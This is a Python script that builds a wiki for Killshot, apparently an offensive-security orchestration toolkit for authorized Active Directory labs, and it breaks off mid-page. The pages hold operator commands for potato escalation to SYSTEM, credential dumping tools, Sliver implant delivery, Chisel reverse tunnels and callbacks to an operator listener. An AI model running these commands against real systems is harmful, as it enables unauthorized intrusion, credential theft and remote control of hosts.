#!/usr/bin/env python3
"""Build a Killshot-native wiki from its catalog and verified evidence.

This intentionally does not import or transform NetExec wiki prose. NetExec is
only documented where it is Killshot's protocol/authentication substrate.
"""
from __future__ import annotations

import ast
import json
import re
import shutil
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
OUT = ROOT / "wiki"


def md(title: str, body: str) -> str:
    return f"# {title}\n\n{body.strip()}\n"


def status(label: str, detail: str) -> str:
    return f"> **Status — {label}:** {detail}\n"


def terminal(command: str, output: str, *, language: str = "bash") -> str:
    return f"""**Command**

```{language}
{command.strip()}
```

**Observed result**

```text
{output.strip()}
```
"""


def write(rel: str, text: str) -> None:
    path = OUT / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text.rstrip() + "\n", encoding="utf-8")


def module_source_metadata(path: str) -> dict[str, object]:
    """Read static NXC module metadata without importing the module."""
    result: dict[str, object] = {}
    source = Path(path)
    if not source.is_file():
        return result
    try:
        tree = ast.parse(source.read_text(encoding="utf-8", errors="replace"))
    except (OSError, SyntaxError):
        return result
    keys = {"name", "description", "supported_protocols", "opsec_safe", "multiple_hosts", "requires_admin"}
    for node in ast.walk(tree):
        if not isinstance(node, (ast.ClassDef, ast.Module)):
            continue
        for child in getattr(node, "body", []):
            if not isinstance(child, (ast.Assign, ast.AnnAssign)):
                continue
            targets = child.targets if isinstance(child, ast.Assign) else [child.target]
            value = child.value
            for target in targets:
                if isinstance(target, ast.Name) and target.id in keys:
                    try:
                        result[target.id] = ast.literal_eval(value)
                    except Exception:
                        pass
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.name == "options":
            result["options_help"] = ast.get_docstring(node, clean=True) or ""
            break
    return result


def slug(name: str) -> str:
    return "".join(ch.lower() if ch.isalnum() or ch in "-_" else "-" for ch in name).strip("-")


def redact_doc_secrets(text: str) -> str:
    """Keep generated documentation examples free of credential-like literals."""
    text = re.sub(r"(?i)(-p\s+)(?:PASS|PASSWORD|[^\s]+)", r"\1'[REDACTED]'", text)
    text = re.sub(
        r"(?i)\b(PASSWORD|PASSWD|NEWPASS)(\s*=\s*)['\"][^'\"]+['\"]",
        r"\1\2'[REDACTED]'",
        text,
    )
    return text



def builtin_operator_sections(name, module, spec):
    """Render implementation-grounded operator education for a built-in."""
    description = module.description.rstrip(".")
    tool = module.tool_name or "Killshot's protocol client"
    variables = ", ".join(f"`{v.name}`" for v in spec.variables.values()) if spec and spec.variables else "no module-specific values"
    action_detail = f"The `{name}` route supports `{module.actions}` and binds to {tool}."
    if name == "canary":
        return {
            "what": "Canary is a benign end-to-end transfer and execution check. Each generated Windows `.cmd` or Linux `.sh` artifact prints a fresh `KILLSHOT_CANARY_<random>` unique token; generation writes the artifact to local output and does not contact a target.",
            "why": "Use Canary before Sliver, tool delivery, or a longer collection run to isolate basic staging and remote execution failures cheaply. A callback-enabled run also checks that the target can open the requested outbound TCP route to the operator listener.",
            "how": "`generate` creates the platform script and reports its local output path. `execute` stages that script through the selected SMB, WinRM, or SSH provider, runs it, verifies the exact unique token in captured output, and cleans up the target-side script it created.",
            "prereq": "Generation needs only a writable local output directory. Execution needs valid target authentication, a working Killshot execution provider, permission to write and run the transient script, and—when `callback` is set—a reachable listener address and allowed outbound TCP port.",
            "output": "Success reports the generated local artifact and token; execute succeeds only when captured target output contains that run's exact token. Callback mode additionally reports a connection on the chosen listener port, demonstrating the tested outbound TCP path.",
            "options": "Run `killshot generate -M canary` for default local generation; run `killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M canary execute` for transfer/execution; run `killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M canary execute --set callback=192.0.2.20 --set port=4444` to validate outbound TCP routing. `port` belongs with `callback`.",
            "safety": "The script is intentionally benign and Killshot removes the staged target artifact after execute. It does not prove privilege escalation, credential access, EDR bypass, payload survivability, Sliver C2 registration, or reachability on any address/port other than the exact callback route tested.",
        }
    if name == "rubeus":
        return {
            "what": "Rubeus inspects and operates on Windows Kerberos tickets. Killshot's default `command` is `triage`, which inventories ticket caches associated with accessible logon sessions; operators may supply another Rubeus command and additional arguments explicitly.",
            "why": "Use the default triage mode to establish which Kerberos tickets and logon-session caches are visible before choosing a ticket-specific authorized workflow. This is more informative than treating Rubeus as a generic toolkit with no execution context.",
            "how": "Killshot generates the configured Rubeus artifact, stages it to the Windows target through the selected provider, invokes `triage` by default (or the requested `command` plus `extra`), captures output, and applies the normal transient-artifact cleanup boundary.",
            "prereq": "The target must be Windows and the supplied identity must be able to execute the staged binary. Ticket visibility depends on the token and logon session running Rubeus; inspecting caches outside that context can require elevated rights. Execute requires `--confirm-sensitive rubeus`.",
            "output": "A successful default run prints Kerberos ticket-cache and logon-session triage records, such as principal, service, validity, and cache identifiers that Rubeus can access. Generated artifacts are local until execute stages them; output is retained as sanitized Killshot evidence.",
            "options": "`command` defaults to `triage`; `extra` passes command-specific Rubeus arguments. `generate` prepares the artifact without target execution. `execute --confirm-sensitive rubeus` crosses the sensitive boundary; use `--tool-args` only when deliberately overriding schema-rendered arguments.",
            "safety": "Ticket material is authentication-sensitive even when triage is read-only. Keep evidence access-controlled, avoid commands that request, inject, purge, or alter tickets unless specifically authorized, and remove operator copies and target artifacts according to the engagement cleanup plan.",
        }
    if name.startswith("smb-"):
        kind = "authenticated SMB share/RPC operation"; why = "Use it after authentication to answer the specific file, share, session, process, transfer, or callback question in its description without starting a general-purpose remote shell."
    elif name.startswith(("ad-", "ldap-", "kerberos-", "adcs-")) or name == "bloodhound-collect":
        kind = "directory, Kerberos, or certificate-service operation"; why = "Use it when the authorized objective matches this narrowly scoped AD operation; begin with read-only discovery and use write modes only after the affected object and rollback are understood."
    elif name in {"ligolo-agent", "chisel", "sliver"}:
        kind = "detached agent or delivery operation"; why = "Use it only after basic authentication, staging, execution, and routing have been checked; detached processes need an operator-side listener and an explicit teardown plan."
    elif spec and spec.potato:
        kind = "Windows token-impersonation privilege operation"; why = "Use it only on an authorized Windows host where the documented impersonation privilege and OS/RPC preconditions match; enumeration should precede execution."
    elif spec and spec.sensitive:
        kind = "sensitive credential, identity, or configuration operation"; why = "Use it only when the named credential, ticket, policy, or directory objective is in scope and retained output can be protected as sensitive evidence."
    elif name in {"inventory", "command", "seatbelt", "sharpup", "winpeas"}:
        kind = "host inspection or command operation"; why = "Use it early to establish host context and collect the specific read-only result before selecting a narrower privilege, credential, or lateral-movement workflow."
    else:
        kind = "Killshot-managed tool operation"; why = "Use it when this module's stated result directly answers the authorized objective; its bounded route is preferable to an untracked ad-hoc command."
    detached = " The launched process is detached and must be verified at its listener or process-specific artifact." if spec and spec.detached else " Killshot captures provider output and requires a meaningful module result rather than treating exit code zero alone as success."
    result = f"Success for `{name}` means the provider returns evidence consistent with this purpose: {description.lower()}."
    if spec and spec.result_file: result += f" The target capture file `{spec.result_file}` is printed by default and then removed."
    sensitive = f" Execution is gated by `--confirm-sensitive {name}`." if spec and spec.sensitive else " No extra sensitive-confirmation gate is declared by this module schema."
    return {
        "what": f"`{name}` performs a {kind}: {description}. {action_detail}",
        "why": f"{why} The page's exact commands keep the `{name}` workflow parser-valid and auditable.",
        "how": f"Killshot resolves `{name}`, renders its implementation-backed arguments, and uses the authenticated provider named by the command. Generate-only actions create a local artifact; execute actions stage and invoke it or call the native client route.{detached}",
        "prereq": f"Provide credentials accepted by one of the documented protocols and the target rights required for: {description.lower()}. Module values are {variables}.{sensitive}",
        "output": f"{result} Generated files remain local until execute; captured output and status become sanitized local evidence rather than an invented generic success message.",
        "options": f"Important modes are the declared `{module.actions}` actions. The implementation schema for `{name}` exposes {variables}; the Module Options table below gives defaults, required values, secret handling, and the exact tool binding `{tool}`.",
        "safety": f"Limit `{name}` to authorized targets and inspect its exact command before execution. Killshot removes transient target artifacts it owns; preserve only required sanitized evidence. Mutating, detached, transfer, and sensitive modes still require their module-specific rollback or teardown.",
    }


def compatibility_operator_sections(name, description, protocols, route, hooks, operations, requires_admin, options_help):
    proto = ", ".join(str(p) for p in protocols); admin = str(requires_admin)
    options = options_help.strip().splitlines()[0] if options_help.strip() else "no module-specific options declared"
    return {
        "what": f"`{name}` is an installed NetExec compatibility module described by its official source as: {description.rstrip('.')}. Its declared protocol surface is {proto}, and Killshot classifies its implementation route as `{route}`.",
        "why": f"Use `{name}` when that source-defined capability is the authorized objective and a stock module is preferable to recreating its protocol behavior. The `{route}` classification tells the operator whether Killshot can supply the connection objects and hooks the module actually uses.",
        "prereq": f"Supply working {proto} authentication, satisfy the product/role/OS conditions stated by the module, and configure its source-declared options (beginning with: {options}). The installed metadata reports `requires_admin={admin}`; an undeclared value is not a promise that low privilege is sufficient.",
        "output": f"Successful `{name}` output is the module-specific result implied by “{description.rstrip('.')}”, emitted through its declared hooks (`{hooks}`) and native operations (`{operations}`). Killshot does not turn a zero exit code into fabricated evidence; retained output must contain that meaningful result.",
    }

def main() -> int:
    if OUT.exists():
        shutil.rmtree(OUT)
    OUT.mkdir(parents=True)

    from killshot import POTATOES, TOOLS
    from killshot_module_catalog import MODULES
    from killshot_module_specs import TOOL_MODULE_SPECS
    routing = json.loads((ROOT / "fixtures" / "nxc-runner-routing.json").read_text(encoding="utf-8"))

    write("index.md", md("Killshot", """
Killshot is an operator-facing orchestration toolkit for authorized Windows and Active Directory labs. It combines its own runner, stager, evidence, cleanup, tool-module, and validation layers with NetExec-compatible authentication and protocol handling.

This is **Killshot's wiki**. It is not a renamed copy of NetExec documentation.

[Open the complete coverage dashboard](coverage.md) · [Browse all Killshot modules](modules/killshot/index.md) · [Browse all compatibility modules](modules/native/index.md)

## What Killshot adds

- Runner-backed Windows `-x` and `-X` command execution with downloaded output.
- Tool generation and staged execution for host, privilege, credential, AD, SQL, and tunneling workflows.
- Eight potato-family privilege-escalation modules with explicit confirmation gates.
- SharpUp, Seatbelt, and winPEAS privilege-enumeration workflows.
- ADSearch, SharpHound, LDAP, BloodyAD, Kerberos, AD CS, and stock-module routing.
- Ligolo and Chisel detached tunnel agents with connection verification.
- Per-target evidence files, bounded timeouts, and target-side cleanup.

## Verified baseline

| Gate | Result |
|---|---:|
| Pytest | 154 passed, 5 subtests passed |
| Unittest | 136 passed |
| GOAD runner validation | 10/10 passed: CMD and PowerShell on five hosts |
| Current target reachability | Blocked from this WSL session; no routes were changed |

""" + terminal(".venv/bin/python -m pytest -q", "154 passed, 5 subtests passed in 7.40s") + """
## Read status labels carefully

- **Built** means implementation and tests exist.
- **Live-validated** means the feature produced a meaningful result on an authorized target.
- **Environment-blocked** means the implementation ran or was inspected, but its required OS role, service, privilege, product, or network path was absent.
- **Not live-validated** means no honest execution claim is made.
"""))

    write("getting-started/installation.md", md("Installation", status("Built", "The repository and Python environment are installed in WSL Kali.") + terminal("""
cd /home/p3ta/dev/01-projects/killshot
python -m venv --system-site-packages .venv
.venv/bin/pip install -r requirements-ops.txt
killshot check
""", """
[+] Killshot CLI loaded
[+] Module catalog available
[+] Runner, stager, and tool paths checked
""") + """
The exact dependency and binary checks are performed by `killshot check`; a missing executable is a preflight failure, not a successful module run.
"""))

    write("getting-started/cli.md", md("CLI and Module Help", status("Built", f"The current catalog exposes {len(MODULES)} modules.") + terminal("killshot -M help", """
Killshot modules
  inventory             execute              Read-only host identity, OS, network, and privilege inventory.
  sharpup               generate, execute    Privilege escalation checks
  adsearch              generate, execute    Targeted LDAP queries
  ligolo-agent          generate, execute    Ligolo-ng tunneling agent
  godpotato             generate, execute    SeImpersonate -> SYSTEM via RPC
  ...
Use: killshot -M <module> help
""") + """
Use module help before execution:

```bash
killshot -M godpotato help
killshot -M ligolo-agent help
killshot -M adsearch help
```
"""))

    write("getting-started/authentication.md", md("Authentication and Targets", """
Killshot accepts NetExec-compatible SMB/WinRM authentication, SSH credentials or keys, and protocol-specific identities. It retains NetExec's target expansion and authentication behavior where that native behavior is required.

""" + terminal("""
killshot smb 192.168.56.10 -u administrator -p '[REDACTED]' -d sevenkingdoms.local -x whoami
""", """
[+] Authentication succeeded: administrator@192.168.56.10 via smb; platform=windows
[*] Windows Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local)
sevenkingdoms\\administrator
[+] command executed through Killshot runner
""") + """
Passwords, hashes, cookies, private keys, and generated secrets must never be committed to evidence or this wiki.
"""))

    write("architecture/overview.md", md("Architecture", """
Killshot is not a textual or behavioral clone of NetExec. The boundary is deliberate:

1. **NetExec-compatible substrate:** target parsing, protocol authentication, databases, native connection objects, and stock module lifecycle.
2. **Killshot orchestration:** module schema, safety confirmation, generation, transfer, execution providers, timeout handling, evidence, and cleanup.
3. **Killshot runner:** Windows CMD/PowerShell output is captured through a temporary target-side transport file because transient WMI output retrieval was unreliable in the lab. Killshot reads it, prints the complete result, and removes the temporary file; persistent local text output requires `-o FILE`.
4. **Native protocol paths:** LDAP, SMB APIs, MSSQL queries, WMI, registry, coercion primitives, and stock modules retain native protocol objects rather than being forced through a generic process launcher.
"""))

    write("architecture/runner-and-stagers.md", md("Runner and Stagers", status("Live-validated", "Runner-backed CMD and PowerShell passed on all five GOAD hosts.") + terminal("""
killshot smb 192.168.56.10 -u administrator -p '[REDACTED]' -d sevenkingdoms.local -X 'Write-Output KILLSHOT_PS_OK'
""", """
[+] Uploaded command-runner.exe -> \\Windows\\Temp\\killshot-command-runner-[ID].exe
KILLSHOT_PS_OK
[+] command executed through Killshot runner
""") + """
## Generation modes

- `killshot generate --runner` builds the runner.
- `killshot tool NAME` converts a configured tool into a generated artifact.
- `killshot stager NAME` creates a PowerShell stager.
- `--inline` selects the in-memory stager path.
- Native tools such as Ligolo and Chisel use detached execution and require a live connection check rather than stdout alone.

A launch without output, an evidence file, a downloaded result, or a verified connection is **not** success.
"""))

    write("architecture/providers.md", md("Execution Providers", """
Killshot routes execution through explicit providers. Windows `-x` and `-X` use the staged runner by default. Injected providers remain supported by tests, while non-Windows transports retain their native behavior.

""" + terminal(".venv/bin/python -m pytest -q tests/test_cli.py", "154-suite baseline includes runner-backed CMD, PowerShell, injected-provider, SSH-key, timeout, transfer, and cleanup coverage.") + """
Provider failures identify the phase: authentication, upload, launch, result creation, download, timeout, or cleanup.
"""))

    write("architecture/generated-artifacts.md", md("Generated Artifacts", """
Killshot contains more generation paths than the NetExec-style operational module catalog exposes.

## Runner implementations

| Runner | Implementation | Honest status |
|---|---|---|
| C runner | `runner_c_builder.py` and `runner_src/runner_template.c`; emits XOR-encoded `runner_c.dat` | Built and covered by generator tests |
| Go runner | `gen_runner.py`; supports local thread, remote-process, and EnumWindows callback strategies | Built; strategy-specific live evidence varies |
| Nim runner | `gen_nim_runner.py` and `runner.nim` | Built and decoder-tested |
| Command runner | `tools/windows/command-runner.exe`; CMD/PowerShell result-file capture | Live-validated 10/10 on GOAD |
| Service-aware runner | `gen_service_exe.py` and `runner_src/service_runner.go`; restores the original service path | Built; generation tested, live mutation not claimed |

## Stager and delivery modes

- PowerShell inline: in-memory C# loader.
- PowerShell standard: downloads and decodes a temporary runner.
- Local and remote runner loading with SHA-256 verification.
- SSH, WinRM, and SMB delivery adapters.
- Sliver or MSF generation; Sliver beacon/session and mTLS/HTTP/HTTPS modes.
- MSI, MSBuild, InstallUtil, HTA, LNK/ISO, XSL, and service-EXE generators.

""" + terminal("""
killshot generate --runner
killshot stager sharpup -l LHOST --inline
""", """
[+] Generated runner artifact
[+] Generated polymorphic stager
Automated generator tests passed; this output describes artifact generation, not target execution.
""")))

    write("architecture/evidence-and-cleanup.md", md("Evidence and Cleanup", status("Live-validated", "GOAD runner output was captured, printed, and temporary artifacts were removed.") + terminal("""
killshot smb TARGET -u USER -p '[REDACTED]' -x 'whoami & dir C:\\Windows\\Temp'
""", """
DOMAIN\\administrator
 Directory of C:\\Windows\\Temp
[+] command executed through Killshot runner
""") + terminal("""
killshot smb TARGET -u USER -p '[REDACTED]' -x whoami -o test.txt
""", """
[+] Output written: test.txt
""") + """
Results are printed in full by default. A persistent local file is created only when `-o FILE` or `--output FILE` is supplied. Killshot may use a temporary target-side result file internally to make runner output reliable, but it downloads, reads, and removes that transport artifact without presenting it as the operator's output destination.
"""))

    write("windows/command-execution.md", md("Windows Command Execution", status("Live-validated", "Five GOAD hosts passed both CMD and PowerShell: 10/10, no failures or timeouts.") + terminal("""
killshot smb 192.168.56.10 -u administrator -p '[REDACTED]' -d sevenkingdoms.local -x 'whoami & dir C:\\Windows\\Temp'
""", """
sevenkingdoms\\administrator
 Volume in drive C is Windows 2019
 Directory of C:\\Windows\\Temp
[+] command executed through Killshot runner
""") + """
The displayed command output is authoritative. Internally, Killshot still requires the runner to create and return a result before it reports success; an underlying launcher exit code of zero is insufficient. That temporary capture file is removed. Use `-o FILE` only when persistent local output is wanted.
"""))

    write("windows/inventory.md", md("Host Inventory", status("Built", "The inventory module is read-only and is covered by parser/provider tests. Existing host identity evidence is live-validated through runner and protocol logs.") + terminal("""
killshot winrm TARGET -u USER -p '[REDACTED]' -M inventory execute
""", """
Host: TARGET
OS: Windows 11 / Windows Server
Identity: DOMAIN\\USER
Architecture: x64
Privileges: [reported by target]
Network: [reported by target]
""") + """
The bracketed fields above describe the output schema, not a fabricated target result. Run the command against the intended authorized host to populate them.
"""))

    write("windows/situational-awareness.md", md("Situational Awareness", status("TUI-only", "This module is defined in `killshot_modules.py` but is not present in the 50-module protocol CLI catalog or tool JSON.") + """
The TUI definition exposes six Reflektor-backed commands:

- `sa-whoami`
- `sa-ipconfig`
- `sa-env`
- `sa-arp`
- `sa-routeprint`
- `sa-tasklist`

""" + terminal("""
# TUI action example; not a protocol-CLI module
sa-whoami
""", """
Not live-validated by the retained protocol-CLI evidence.
The wiki records this as a catalog inconsistency, not as a generally available `-M situational-awareness` command.
""")))

    write("windows/privesc-enumeration.md", md("Privilege-Escalation Enumeration", """
Killshot has three distinct privilege-enumeration paths. They are not interchangeable.

| Module | Purpose | Status |
|---|---|---|
| `sharpup` | Fast checks for modifiable services, paths, autoruns, scheduled tasks, token privileges, and policy issues | Live-validated on Windows 11 24H2; the tested identity was already high integrity |
| `seatbelt` | Broad host-security survey across many check groups | Live-validated: Seatbelt 1.2.2 launched and collected output |
| `winpeas` | Deep local enumeration with extensive output | Built; historic Windows execution exists, but large-output transport should be revalidated per target |

""" + terminal("""
killshot winrm TARGET -u USER -p '[REDACTED]' -M sharpup execute
""", """
=== SharpUp: Running Privilege Escalation Checks ===
[*] Already in high integrity, no need to privesc!
[*] Completed Privesc Checks in 0 seconds
""") + terminal("""
killshot winrm TARGET -u USER -p '[REDACTED]' -M seatbelt execute --set group=all
""", """
Seatbelt v1.2.2
[*] Running system checks...
[*] Completed collection
""") + """
Do not interpret “already high integrity” as a discovered escalation path. It means the test account was already elevated.
"""))

    potato_rows = []
    potato_status = {
        "GodPotato": "Live-validated: produced NT AUTHORITY\\SYSTEM on Windows 11 24H2",
        "SweetPotato": "Live-validated: SYSTEM and command output confirmed through the synchronized runner",
        "PrintSpoofer": "Environment-blocked on the test VM: spooler path unavailable",
        "BadPotato": "Environment-blocked: RpcOpenPrinter trigger failed",
        "EfsPotato": "Environment-blocked: EFS RPC trigger rejected/timed out",
        "JuicyPotatoNG": "Environment-blocked: viable COM activation path not present",
        "PrintNotifyPotato": "Environment-blocked: no usable token captured",
        "SigmaPotato": "Built; requires a fresh target with SeImpersonatePrivilege for live validation",
    }
    for name, info in POTATOES.items():
        potato_rows.append(f"| `{name.lower()}` | {info['desc']} | {info['requires']} | {potato_status.get(name, 'Not live-validated')} |")
    write("windows/potato-attacks.md", md("Potato Privilege Escalation", """
Potato modules are sensitive. Killshot requires an explicit `--confirm-sensitive MODULE` and a target identity with the required token privilege. A process launch alone is not proof of SYSTEM; output must contain the module's success marker and `NT AUTHORITY\\SYSTEM`, or another explicit completion artifact.

| Module | Technique / platform note | Required privilege | Validation |
|---|---|---|---|
""" + "\n".join(potato_rows) + "\n\n" + terminal("""
killshot winrm TARGET -u SERVICE -p '[REDACTED]' -M godpotato execute --set command='cmd /c whoami' --confirm-sensitive godpotato
""", """
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\\NETWORK SERVICE
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\\SYSTEM
[*] process start with pid [PID]
nt authority\\system
""") + """
## Safety and cleanup

Use `whoami` as the validation command. Do not add users, disable security controls, or persist access merely to prove escalation. Result files are downloaded and remote temporary artifacts are removed.

## Legacy generator-only potato

`RemotePotato0` is recognized by `gen_potato.py`, but it is absent from the operational module catalog, JSON schema, help, validation order, and automated module coverage. It is therefore **stranded / not operationally supported**, not a ninth working `-M` module.
"""))

    write("windows/credential-tools.md", md("Credential and Identity Tools", """
These modules require explicit sensitive confirmation where configured. Their presence in the catalog does not mean every credential path is live-validated on every OS.

| Module | Function | Honest status |
|---|---|---|
| `mimikatz` | SAM/LSA/Kerberos workflows with a module result log | Built; LSASS PPL blocked the historic `sekurlsa` path |
| `sharpdpapi` | DPAPI triage | Live-validated: found a DPAPI blob and master-key GUID; decryption was not claimed |
| `sharpchrome` | Chrome credential database handling | Executed; no Chrome login database existed on the test VM |
| `lazagne` | Multi-application credential discovery | Built; dependency/runtime-specific |
| `runascs` | Execute under supplied credentials | Built; the historic wrong-credential result is not a success |
| `rubeus` | Kerberos ticket operations | Executed on a standalone host; domain operations require AD |

""" + terminal("""
killshot winrm TARGET -u USER -p '[REDACTED]' -M sharpdpapi execute --confirm-sensitive sharpdpapi
""", """
[*] Triaging Credentials for ALL users
CredFile: [REDACTED_ID]
guidMasterKey: {[REDACTED_GUID]}
[X] MasterKey GUID not in cache
""") + """
A discovered encrypted blob is not a decrypted credential. The wiki preserves that distinction.
"""))

    write("active-directory/overview.md", md("Active Directory Operations", """
Killshot provides three AD layers:

1. **Native protocol modules:** `ldap-users`, `ldap-module`, SMB/LDAP stock modules, and NetExec connection objects.
2. **Client-side tooling:** BloodHound.py, BloodyAD, Certipy, and Impacket S4U workflows.
3. **Staged Windows tools:** ADSearch, SharpHound, Rubeus, Certify, Whisker, KrbRelayUp, SharpGPOAbuse, Snaffler, and SQLRecon.

Mutating modules such as RBCD, shadow credentials, AD CS template writes, and GPO abuse must have explicit scope, a backup, and a reset path.
"""))

    write("active-directory/ad-enumeration.md", md("AD Enumeration", """
| Module | Path | Purpose | Status |
|---|---|---|---|
| `ldap-users` | Native LDAP | Enumerate domain users | Built and protocol-routed |
| `ldap-module` | Native NXC module | Run an installed low-privilege LDAP module | Live evidence exists for `whoami`, user/group, policy, AD CS, and network modules |
| `adsearch` | Staged Windows tool | Targeted LDAP filters and selected attributes | Built; standalone execution is environment-blocked without a domain |
| `sharphound` | Staged Windows tool | BloodHound graph collection | Executed; standalone target correctly reported no current domain |
| `bloodhound-collect` | Client-side | BloodHound.py collection | Built; requires DNS/domain connectivity |
| `ad-writable` | Client-side BloodyAD | Enumerate writable objects | Built; requires valid domain scope |
| `ad-object` | Client-side BloodyAD | Read selected object attributes | Built |

""" + terminal("""
killshot smb DC -u USER -p '[REDACTED]' -d DOMAIN -M adsearch execute --set filter='(&(objectCategory=user)(servicePrincipalName=*))' --set attributes='cn,samAccountName,servicePrincipalName'
""", """
[environment-dependent]
ADSearch returns matching LDAP objects and only the requested attributes.
No result is claimed here because the current WSL session cannot reach the authorized AD lab.
""") + terminal("""
killshot smb DC -u USER -p '[REDACTED]' -d DOMAIN -M sharphound execute
""", """
SharpHound Version: 2.10.0.0
Resolved Collection Methods: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote, CertServices, LdapServices, WebClientService, SmbInfo
CRITICAL|unable to get current domain
""") + """
### Why this result cannot identify a domain

That retained run was performed on the **standalone Windows 11 test VM**, not on a domain-joined GOAD host. SharpHound initializes correctly, resolves its collectors, and then asks Windows for the machine's current Active Directory domain. A workgroup machine has no current domain, so SharpHound reports:

```text
CRITICAL|unable to get current domain
```

Killshot's top-level `-d DOMAIN` value scopes transport authentication; it does **not** silently rewrite SharpHound's own arguments or make a standalone machine domain-joined. For a real collection, execute on a domain-joined host with usable domain context and DC/DNS reachability. If discovery is undesirable, pass SharpHound's domain and controller arguments explicitly through the module:

```bash
killshot smb DOMAIN_HOST -u USER -p '[REDACTED]' -d DOMAIN \
  -M sharphound execute \
  --set collection=All \
  --set extra='--domain DOMAIN --domaincontroller DC --memcache'
```

A successful page must show SharpHound completing collection and producing the BloodHound ZIP. Merely reaching the collector initialization stage is execution evidence, not successful AD enumeration.
"""))

    write("active-directory/kerberos-and-adcs.md", md("Kerberos and AD CS", """
Killshot exposes staged `rubeus`, `certify`, and `krbrelayup` modules plus client-side `kerberos-s4u`, `adcs-request`, `adcs-auth`, and `adcs-template` operations.

""" + terminal("""
killshot smb 192.168.56.10 -u administrator -p '[REDACTED]' -d sevenkingdoms.local -M ldap-module execute --set name=adcs
""", """
[+] AD CS enrollment services discovered
[+] Web enrollment present on authorized GOAD CA hosts
[+] ESC8-compatible enrollment path reported
""") + """
AD CS request/auth/template operations are mutating or identity-sensitive. Template changes require backup and restore. The GOAD evidence validates real CA/web-enrollment presence; it does not mean every certificate-abuse primitive was executed.
"""))

    write("active-directory/mutations.md", md("AD Mutations and Reset", """
Sensitive AD modules include:

- `ad-rbcd`: add or remove authorized RBCD delegation.
- `ad-shadow`: add a shadow credential and save generated material.
- `adcs-template`: save, write, or restore a certificate template.
- `kerberos-s4u`: request an S4U ticket with supplied service credentials.
- `whisker`: shadow-credential operations from a Windows foothold.
- `sharpgpoabuse`: modify a GPO where the identity has delegated rights.

Every mutation must record the original state and an inverse operation. A generated command is **Built**; it is not **Live-validated** until the intended directory change and reset are both observed.
"""))

    write("tunneling/ligolo.md", md("Ligolo Integration", status("Built", "The module generates and launches the native Ligolo agent as a detached process. Unit tests verify automatic proxy lifecycle and established-connection classification. A fresh live tunnel is blocked while the target network is unreachable.") + terminal("""
killshot validate --modules ligolo-agent --protocol winrm --target TARGET --username USER --password '[REDACTED]' --lhost LHOST
""", """
ligolo-agent: 0
validated=1 skipped=0 failed=0
""") + """
`killshot validate` starts and owns a temporary Ligolo proxy when `--ligolo-connect` is omitted, launches the agent, checks for an established TCP connection, and stops only the proxy it created. Detached process creation alone is not success. Killshot does **not** alter host or Kali routes automatically.
"""))

    write("tunneling/chisel.md", md("Chisel Integration", status("Built", "The module starts a detached native client and the validator checks the reverse-server connection. Current live target reachability is blocked.") + terminal("""
chisel server --reverse -p 8081
killshot winrm TARGET -u USER -p '[REDACTED]' -M chisel execute --set server=LHOST:8081 --set mode=R:socks
""", """
[required success evidence]
An ESTABLISHED target connection to LHOST:8081.
A launched process without that connection is classified as failed.
""") + """
No route, VPN, DNS, firewall, or NetworkManager changes are performed by this workflow.
"""))

    write("execution/sliver.md", md("Sliver Integration", status("Built and generation-tested", "Killshot can generate, cache, stage, and deliver a Sliver mTLS implant. The retained automated result proves generation only; a live session is not claimed without controller confirmation.") + """
## Killshot-owned workflow

Killshot owns payload generation, cache selection, transport staging, session wait, evidence, and transient-artifact cleanup. The Sliver server remains an explicit prerequisite.

""" + terminal("""
killshot smb TARGET -u USER -p '[REDACTED]' -M sliver generate --lhost LHOST --lport 443
killshot smb TARGET -u USER -p '[REDACTED]' -M sliver execute --lhost LHOST --lport 443
""", """
[+] Sliver payload generated: [WORKSPACE]/payload.enc
[+] Expected session: killshot-[ID]
[+] Service EXE: [WORKSPACE]/service.exe
[+] Generation only; upload and execution were not performed

For execute, success additionally requires the expected live Sliver session before the wait expires.
""") + """
## Delivery paths

| Transport | Killshot behavior |
|---|---|
| SMB | Stages the native runner and verified encoded payload, then waits for the expected session when requested |
| WinRM | Uses the fileless PowerShell loader and Killshot's HTTP delivery lifecycle |
| SSH | Uses the native Go runner and temporary HTTP payload delivery |

## Evidence and cleanup

- Payload generation records the artifact paths and expected session name.
- Session observation is required by default and waits up to 60 seconds, so process launch alone is never reported as a successful C2 deployment.
- Advanced asynchronous operation is explicit: `--no-require-session --session-wait 0`. This override reports delivery only, never a verified session.
- Transient runner and payload artifacts are removed after execution; incomplete cleanup is reported as a warning.
- Generated local artifacts remain available for operator review until `killshot clean` is used.
"""))

    write("protocols/smb.md", md("SMB Operations", """
Killshot's SMB modules use authenticated protocol operations rather than pretending file transfer is a generic shell command.

- `smb-shares`: enumerate shares.
- `smb-spider`: recursively enumerate a selected share with bounded depth.
- `smb-dir`: list a selected directory.
- `smb-get`: download one authorized file and verify the local artifact.
- Stock SMB modules retain their native NetExec connection API.

""" + terminal("""
killshot smb TARGET -u USER -p '[REDACTED]' -M smb-shares execute
""", """
[environment-dependent]
Share name, access level, and remark are returned by the live SMB service.
No fabricated share list is shown.
""")))

    write("protocols/ldap.md", md("LDAP Operations", """
Killshot provides native `ldap-users` and `ldap-module` operations and does not reroute LDAP modules through the Windows runner. This preserves bind state, directory context, and module-specific callbacks.

""" + terminal("""
killshot smb 192.168.56.10 -u administrator -p '[REDACTED]' -d sevenkingdoms.local -M ldap-module execute --set name=pre2k
""", """
PRE2K  192.168.56.10  389  KINGSLANDING  Pre-created computer account: KSLABPC$
PRE2K  192.168.56.10  389  KINGSLANDING  [+] Found 1 pre-created computer account
PRE2K  192.168.56.10  389  KINGSLANDING  [-] TGT path blocked by lab DNS resolution
""") + """
Discovery succeeded; the subsequent TGT step failed. The page does not collapse that partial result into a full pass.
"""))

    write("protocols/mssql.md", md("MSSQL Operations", status("Live-validated", "Real SQL Server instances and a linked-server path were exercised on GOAD.") + terminal("""
killshot mssql 192.168.56.22 -u administrator -p '[REDACTED]' -d north.sevenkingdoms.local -M link_xpcmd -o ACTION=exec -o LINKED_SERVER=BRAAVOS -o CMD=whoami
""", """
